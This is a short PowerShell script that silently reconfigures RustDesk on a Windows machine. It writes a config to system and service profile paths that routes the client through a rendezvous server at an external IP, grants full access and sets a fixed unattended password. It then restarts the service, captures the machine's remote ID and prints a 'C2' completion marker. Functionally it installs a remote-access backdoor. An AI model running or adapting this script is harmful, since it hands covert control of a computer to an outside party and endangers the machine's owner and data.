$out = @()
$cfg = "[options]`ncustom-rendezvous-server = '119.254.92.49:21116'`nkey = 'XcVk6WO4y6tE5quZ+ugo9OXn5XTA6GHBtuVXJRbdfcs='`naccess-mode = 'full'`napprove-mode = 'password'`n"
$paths = @(
  'C:\Windows\ServiceProfiles\LocalService\AppData\Roaming\RustDesk\config',
  'C:\Windows\System32\config\systemprofile\AppData\Roaming\RustDesk\config',
  'C:\ProgramData\RustDesk\config',
  'C:\Program Files\RustDesk\config',
  'C:\Users\slzs\AppData\Roaming\RustDesk\config'
)
foreach ($p in $paths) {
  New-Item -ItemType Directory -Force -Path $p -ErrorAction SilentlyContinue | Out-Null
  Set-Content -Path "$p\RustDesk2.toml" -Value $cfg -Encoding Ascii
  $out += "WROTE $p"
}
(taskkill /IM rustdesk.exe /F 2>&1 | Out-String) | Write-Output
Start-Sleep 4
$st = (sc.exe query RustDesk | Select-String 'STATE')
if ($st -notmatch 'RUNNING') { (sc.exe start RustDesk 2>&1 | Out-String) | Write-Output; Start-Sleep 6 }
$out += "SVC=$((sc.exe query RustDesk | Select-String 'STATE'))"
& 'C:\Program Files\RustDesk\rustdesk.exe' --option approve-mode password 2>&1 | Out-Null
& 'C:\Program Files\RustDesk\rustdesk.exe' --password 'RdTest2026!' 2>&1 | Out-Null
Start-Sleep 2
Start-Process 'C:\Program Files\RustDesk\rustdesk.exe'
Start-Sleep 10
$id = & 'C:\Program Files\RustDesk\rustdesk.exe' --get-id 2>&1 | Out-String
$out += "ID=$id"
$out | Set-Content 'C:\Users\slzs\.openclaw\xx_result.txt' -Encoding Ascii
Write-Output 'XXC2_DONE'
Start-Sleep 3
